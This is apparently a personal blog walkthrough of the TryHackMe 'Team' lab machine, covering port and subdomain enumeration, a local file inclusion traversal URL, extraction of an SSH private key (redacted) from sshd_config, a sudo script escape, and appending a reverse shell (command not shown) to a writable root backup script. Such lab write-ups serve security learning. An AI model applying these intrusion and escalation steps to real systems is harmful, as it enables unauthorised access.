---
title: "TryHackMe Team Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-08-23 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Team,Walkthrough,Linux]
image :
    path : /assets/img/team/banner.png
---

- Team is a Linux Easy level machine on TryHackMe . we chase a leaked script for a hint , find a dev subdomain vulnerable to local file inclusion , pull an SSH private key out of the sshd config , then hop between users through a sudo script and finally a writable root backup script .

| Name       | Team      |
| ---------- | --------- |
| Level      | Easy      |
| Technology | Linux     |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- the nmap scan shows FTP , SSH and an Apache web server .

```bash
nmap team.thm -sC -sV -p- -T4
```

```
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
```

- the default page hints at adding `team.thm` to `/etc/hosts` . robots.txt gave me a username , and a directory brute force ( with extensions ) turned up an old script .

```bash
feroxbuster -u http://team.thm/ -x php,txt,html
```

- requesting `http://team.thm/scripts/scripts.old` downloaded a backup bash script that leaked an FTP style credential and generally confirmed the "team share" theme .

```bash
read -sp "Enter Username Password: " T3@m$h@r3
```

- a subdomain fuzz then revealed a `dev.team.thm` subdomain , which i also added to my hosts file .

```bash
wfuzz -c -u http://team.thm/ -H "Host: FUZZ.team.thm" -w .../subdomains-top1million-5000.txt --hw 977
```

![](/assets/img/team/20240706200822.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- the dev site had a `script.php?page=` parameter , and it was vulnerable to local file inclusion . using the username from robots.txt , i read the user flag straight away .

```
http://dev.team.thm/script.php?page=../../../../home/dale/user.txt
```

- the hint was pointing at an RSA key , so i used the same LFI to read `/etc/ssh/sshd_config` , and sure enough dale's private key was sitting right there in a comment at the bottom of the file .

```
AllowUsers dale gyles
#Dale id_rsa
#-----BEGIN OPENSSH PRIVATE KEY-----
#<redacted private key body>
#-----END OPENSSH PRIVATE KEY-----
```

- i cleaned up the key ( stripped the leading `#` and spaces ) , saved it to an `id_rsa` file , fixed the permissions and SSH'd in as dale .

```bash
ssh -i id_rsa dale@team.thm
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- checking sudo rights , dale could run `/home/gyles/admin_checks` as gyles . the script reads some input and echoes it in a way i could break out of , so by feeding it a shell escape and spawning a proper tty i landed as gyles .

```bash
sudo -u gyles /home/gyles/admin_checks
script -qc /bin/bash /dev/null
```

![](/assets/img/team/20240706203257.png)

- as gyles , the bash history was intact and pointed me at a backup script run by root .

```
/usr/local/bin/main_backup.sh
```

- that script was writable by me and runs automatically under the root group , so i just appended a reverse shell to it and waited for it to fire back as root .

![](/assets/img/team/20240706204600.png)

```bash
# cat /root/root.txt
```

- that's Team completed . a really well themed box , chaining a leaked script , subdomain enumeration , LFI , an exposed SSH key , a sudo script break out and a writable root backup .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
